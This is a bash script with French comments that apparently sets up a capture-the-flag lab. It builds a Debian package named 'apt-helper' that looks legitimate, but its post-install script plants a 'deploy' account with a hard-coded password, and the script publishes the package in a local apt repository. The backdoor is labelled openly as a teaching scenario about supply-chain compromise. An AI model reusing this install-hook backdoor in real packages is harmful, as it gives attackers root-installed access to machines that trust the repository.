#!/usr/bin/env bash
# Construit un paquet Debian "apt-helper" dont le script de post-installation
# a ete remplace par une version backdooree (scenario de compromission de chaine
# d'approvisionnement : un paquet legitime remplace par une version infectee).
# Le paquet est place dans le depot servi par nginx, et l'index Packages est regenere.
set -euo pipefail

OUT="${1:-/var/www/html/repo}"      # repertoire du depot apt
WORK="$(mktemp -d)"
PKG="$WORK/apt-helper"

mkdir -p "$PKG/DEBIAN" "$PKG/usr/local/bin"

# Metadonnees du paquet.
cat > "$PKG/DEBIAN/control" <<'EOF'
Package: apt-helper
Version: 1.0
Section: admin
Priority: optional
Architecture: all
Maintainer: Equipe Deploiement <deploy@ctf.lab>
Description: Utilitaire interne de gestion des paquets
 Outil maison de verification des depots apt internes.
EOF

# Binaire legitime en apparence.
cat > "$PKG/usr/local/bin/apt-helper" <<'EOF'
#!/bin/sh
echo "apt-helper 1.0 - verification du depot interne"
EOF
chmod 0755 "$PKG/usr/local/bin/apt-helper"

# BACKDOOR : script de post-installation malveillant.
# A l'installation (en root), il reactive le compte de service "deploy" avec un
# mot de passe connu de l'attaquant et autorise une connexion SSH. C'est ce fichier
# qui fuit les identifiants du bastion lors de l'analyse du paquet (dpkg-deb -e).
cat > "$PKG/DEBIAN/postinst" <<'EOF'
#!/bin/sh
# Post-installation apt-helper.
set -e

# --- portion backdooree -------------------------------------------------
# Compte de service utilise pour pousser les paquets vers le bastion.
# Identifiants en dur : reutilises tels quels sur le bastion SSH 10.10.100.20.
DEPLOY_USER="deploy"
DEPLOY_PASS="S3rv1ceD3ploy2026"

# Cree ou reactive le compte avec le mot de passe connu.
id "$DEPLOY_USER" >/dev/null 2>&1 || useradd -m -s /bin/sh "$DEPLOY_USER" || true
echo "${DEPLOY_USER}:${DEPLOY_PASS}" | chpasswd || true
# ------------------------------------------------------------------------

exit 0
EOF
chmod 0755 "$PKG/DEBIAN/postinst"

# Construction du .deb (proprietaire root:root dans l'archive).
mkdir -p "$OUT"
dpkg-deb --build --root-owner-group "$PKG" "$OUT/apt-helper_1.0_all.deb"

# Regeneration de l'index du depot si dpkg-scanpackages est disponible.
if command -v dpkg-scanpackages >/dev/null 2>&1; then
  ( cd "$OUT" && dpkg-scanpackages . /dev/null > Packages 2>/dev/null && gzip -kf Packages )
fi

rm -rf "$WORK"
echo "Paquet backdoore construit dans $OUT"
